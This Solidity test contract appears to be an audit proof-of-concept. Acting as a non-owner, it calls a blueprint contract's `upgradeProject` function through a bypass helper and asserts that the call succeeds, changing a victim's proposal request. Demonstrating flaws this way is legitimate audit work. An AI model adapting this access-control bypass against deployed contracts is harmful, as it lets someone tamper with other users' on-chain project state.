// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "serverURL");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")),
            projectId
        );

        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // The victim's project requestProposalID has been reset by the attacker.
        // The attacker's call succeeding is the forbidden effect.
        assertTrue(blueprint.getLatestProposalRequestID(victim) != bytes32(0), "victim request lost");
    }
}
